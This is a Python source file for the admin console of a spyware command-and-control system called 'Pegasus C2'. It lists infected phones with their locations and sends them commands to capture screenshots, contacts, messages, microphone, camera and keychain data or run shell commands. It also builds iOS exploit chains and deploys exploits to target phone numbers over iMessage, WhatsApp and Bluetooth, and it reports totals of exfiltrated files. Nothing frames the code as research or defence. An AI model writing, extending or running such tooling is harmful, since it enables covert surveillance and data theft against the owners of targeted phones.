#!/usr/bin/env python3
"""
admin_cli.py — Command-line administration tool for Pegasus C2
Provides a rich terminal interface for managing implants, 
deploying exploits, and monitoring exfiltrated data.
"""

import os
import sys
import json
import time
import asyncio
import cmd
import ssl
import websockets
from datetime import datetime, timezone
from typing import Optional, Dict, List
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.layout import Layout
from rich.live import Live
from rich.text import Text
from rich import box
from colorama import init, Fore, Back, Style

init(autoreset=True)
console = Console()


class PegasusAdminCLI(cmd.Cmd):
    """Interactive CLI for Pegasus C2 management."""
    
    intro = f"""
{Fore.CYAN}╔═══════════════════════════════════════════════╗
║     PEGASUS C2 v2.0 - Admin Console          ║
║     Type 'help' for available commands        ║
╚═══════════════════════════════════════════════╝{Style.RESET_ALL}
    """
    prompt = f"{Fore.GREEN}pegasus>{Style.RESET_ALL} "
    
    def __init__(self, host: str = "127.0.0.1", port: int = 8443):
        super().__init__()
        self.host = host
        self.port = port
        self.ws_url = f"wss://{host}:{port}/admin"
        self.ws = None
        self.devices: Dict[str, dict] = {}
        self.stats: dict = {}
        self.selected_device: Optional[str] = None
        self.connected = False
        self.loop = asyncio.new_event_loop()
        asyncio.set_event_loop(self.loop)
    
    def do_connect(self, args):
        """Connect to C2 server: connect [host] [port]"""
        if args:
            parts = args.split()
            if len(parts) >= 1:
                self.host = parts[0]
            if len(parts) >= 2:
                self.port = int(parts[1])
        
        try:
            self.loop.run_until_complete(self._connect())
            self.connected = True
            console.print(f"[green][+] Connected to {self.host}:{self.port}[/green]")
        except Exception as e:
            console.print(f"[red][-] Connection failed: {e}[/red]")
    
    async def _connect(self):
        ssl_context = ssl.create_default_context()
        ssl_context.check_hostname = False
        ssl_context.verify_mode = ssl.CERT_NONE
        
        self.ws = await websockets.connect(
            self.ws_url, ssl=ssl_context, max_size=10485760
        )
        
        # Authenticate
        await self.ws.send(json.dumps({
            "type": "auth", "token": "admin", "role": "operator"
        }))
        
        response = await self.ws.recv()
        data = json.loads(response)
        if data.get("status") == "authenticated":
            # Get initial state
            await self.ws.send(json.dumps({"type": "get_devices"}))
            await self.ws.send(json.dumps({"type": "get_stats"}))
    
    async def _send_command(self, msg: dict):
        if self.ws:
            await self.ws.send(json.dumps(msg))
            response = await asyncio.wait_for(self.ws.recv(), timeout=10)
            return json.loads(response)
        return None
    
    def do_devices(self, args):
        """List all registered implants: devices"""
        if not self.connected:
            console.print("[red]Not connected. Use 'connect' first.[/red]")
            return
        
        try:
            result = self.loop.run_until_complete(
                self._send_command({"type": "get_devices"})
            )
            if result:
                devices = result.get("devices", {})
                table = Table(title="Registered Implants", box=box.ROUNDED)
                table.add_column("ID", style="cyan")
                table.add_column("Name", style="white")
                table.add_column("Type", style="yellow")
                table.add_column("OS", style="magenta")
                table.add_column("Status", style="green")
                table.add_column("Location", style="blue")
                table.add_column("Last Seen", style="white")
                
                for dev_id, dev in devices.items():
                    status = "[green]● Online[/green]" if dev.get("online") else "[red]● Offline[/red]"
                    loc = f"{dev.get('city', '?')}, {dev.get('country', '?')}"
                    last_seen = dev.get("last_seen", "")[:19] if dev.get("last_seen") else "N/A"
                    
                    table.add_row(
                        dev_id[:16] + "...",
                        dev.get("device_name", "Unknown"),
                        dev.get("device_type", "?").upper(),
                        dev.get("os_version", "?"),
                        status,
                        loc,
                        last_seen
                    )
                
                console.print(table)
                self.devices = devices
        except Exception as e:
            console.print(f"[red]Error: {e}[/red]")
    
    def do_select(self, args):
        """Select an implant by ID prefix: select <device_id_prefix>"""
        if not args:
            console.print("[red]Usage: select <device_id_prefix>[/red]")
            return
        
        for dev_id in self.devices:
            if dev_id.startswith(args):
                self.selected_device = dev_id
                dev = self.devices[dev_id]
                console.print(f"[green][+] Selected: {dev_id}[/green]")
                console.print(f"    Name: {dev.get('device_name', 'Unknown')}")
                console.print(f"    Type: {dev.get('device_type', '?')}")
                console.print(f"    OS: {dev.get('os_version', '?')}")
                console.print(f"    Location: {dev.get('city', '?')}, {dev.get('country', '?')}")
                return
        
        console.print(f"[red][-] No device matching '{args}'[/red]")
    
    def do_info(self, args):
        """Show selected implant details: info"""
        if not self.selected_device:
            console.print("[red]No device selected. Use 'select <id>' first.[/red]")
            return
        
        dev = self.devices.get(self.selected_device, {})
        if dev:
            panel = Panel.fit(
                f"[cyan]Device ID:[/cyan] {self.selected_device}\n"
                f"[cyan]Name:[/cyan] {dev.get('device_name', 'Unknown')}\n"
                f"[cyan]Type:[/cyan] {dev.get('device_type', '?')}\n"
                f"[cyan]OS:[/cyan] {dev.get('os_version', '?')}\n"
                f"[cyan]IP:[/cyan] {dev.get('ip_address', 'N/A')}\n"
                f"[cyan]Location:[/cyan] {dev.get('city', '?')}, {dev.get('country', '?')}\n"
                f"[cyan]Coordinates:[/cyan] {dev.get('latitude', 'N/A')}, {dev.get('longitude', 'N/A')}\n"
                f"[cyan]First Seen:[/cyan] {dev.get('first_seen', 'N/A')}\n"
                f"[cyan]Last Seen:[/cyan] {dev.get('last_seen', 'N/A')}\n"
                f"[cyan]Online:[/cyan] {'[green]Yes[/green]' if dev.get('online') else '[red]No[/red]'}\n"
                f"[cyan]Capabilities:[/cyan] {', '.join(dev.get('capabilities', []))}",
                title="Device Information",
                border_style="blue"
            )
            console.print(panel)
    
    def do_cmd(self, args):
        """Send command to selected implant: cmd <type> [params_json]"""
        if not self.selected_device:
            console.print("[red]No device selected.[/red]")
            return
        
        if not args:
            console.print("[red]Usage: cmd <type> [params_json][/red]")
            console.print("Available types: screenshot, location, contacts, messages, mic_start, mic_stop, camera, keychain, file_list, shell, uninstall")
            return
        
        parts = args.split(" ", 1)
        cmd_type = parts[0]
        params = {}
        if len(parts) > 1:
            try:
                params = json.loads(parts[1])
            except:
                params = {"command": parts[1]} if cmd_type == "shell" else {}
        
        command = {
            "target": self.selected_device,
            "type": cmd_type,
            "params": params
        }
        
        try:
            self.loop.run_until_complete(
                self._send_command({"type": "command", "command": command})
            )
            console.print(f"[green][+] Command '{cmd_type}' sent to {self.selected_device[:16]}...[/green]")
        except Exception as e:
            console.print(f"[red]Error: {e}[/red]")
    
    def do_chain(self, args):
        """Build exploit chain: chain <platform> [vector]"""
        parts = args.split() if args else ["ios"]
        platform = parts[0] if len(parts) > 0 else "ios"
        vector = parts[1] if len(parts) > 1 else "imessage"
        
        try:
            result = self.loop.run_until_complete(
                self._send_command({
                    "type": "build_chain",
                    "platform": platform,
                    "vector": vector
                })
            )
            
            if result and "chain" in result:
                chain = result["chain"]
                console.print(f"[cyan]Exploit Chain for {platform.upper()} via {vector}[/cyan]")
                console.print(f"Success Rate: [green]{chain.get('overall_success_rate', 0)*100:.1f}%[/green]")
                console.print(f"Total Payload: [yellow]{chain.get('total_payload_size', 0)} bytes[/yellow]")
                console.print(f"Stages: [magenta]{chain.get('step_count', 0)}[/magenta]")
                
                for stage, modules in chain.get("stages", {}).items():
                    console.print(f"\n[bold]{stage.upper()}[/bold]")
                    for mod in modules:
                        console.print(f"  ├ {mod.get('name')} ({mod.get('cve')}) [{mod.get('success_rate',0)*100:.0f}%]")
        except Exception as e:
            console.print(f"[red]Error: {e}[/red]")
    
    def do_deploy(self, args):
        """Deploy exploit: deploy <vector> [target_phone]"""
        parts = args.split() if args else []
        if not parts:
            console.print("[red]Usage: deploy <vector> [target][/red]")
            console.print("Vectors: imessage, bluetooth, wifi, dns, whatsapp")
            return
        
        vector = parts[0]
        target = {"phone": parts[1]} if len(parts) > 1 else {}
        
        try:
            result = self.loop.run_until_complete(
                self._send_command({
                    "type": "deploy",
                    "vector": vector,
                    "target": target
                })
            )
            
            if result and "result" in result:
                deployments = result["result"].get("deployments", {})
                for vec, dep in deployments.items():
                    status = dep.get("status", "unknown")
                    status_color = "green" if status == "sent" else "yellow"
                    console.print(f"[{status_color}]✓ {vec}: {status}[/{status_color}]")
        except Exception as e:
            console.print(f"[red]Error: {e}[/red]")
    
    def do_stats(self, args):
        """Show C2 statistics: stats"""
        try:
            result = self.loop.run_until_complete(
                self._send_command({"type": "get_stats"})
            )
            
            if result and "stats" in result:
                s = result["stats"]
                panel = Panel.fit(
                    f"[cyan]Total Devices:[/cyan] {s.get('total_devices', 0)}\n"
                    f"[green]Online:[/green] {s.get('online_devices', 0)}\n"
                    f"[red]Offline:[/red] {s.get('offline_devices', 0)}\n"
                    f"[yellow]Exfiltrated Files:[/yellow] {s.get('total_exfiltrated_files', 0)}\n"
                    f"[yellow]Exfiltrated Size:[/yellow] {s.get('total_exfiltrated_size', 0)} bytes\n"
                    f"[blue]Countries:[/blue] {len(s.get('countries', {}))}",
                    title="C2 Statistics",
                    border_style="green"
                )
                console.print(panel)
        except Exception as e:
            console.print(f"[red]Error: {e}[/red]")
    
    def do_exit(self, args):
        """Exit the admin console"""
        console.print("[yellow]Shutting down...[/yellow]")
        if self.ws:
            self.loop.run_until_complete(self.ws.close())
        self.loop.close()
        return True
    
    def do_clear(self, args):
        """Clear the screen"""
        os.system("clear" if os.name == "posix" else "cls")
    
    def default(self, line):
        if line:
            console.print(f"[red]Unknown command: {line}. Type 'help' for list.[/red]")


def main():
    import argparse
    parser = argparse.ArgumentParser(description="Pegasus C2 Admin CLI")
    parser.add_argument("--host", default="127.0.0.1", help="C2 server host")
    parser.add_argument("--port", type=int, default=8443, help="C2 server port")
    args = parser.parse_args()
    
    cli = PegasusAdminCLI(host=args.host, port=args.port)
    cli.cmdloop()


if __name__ == "__main__":
    main()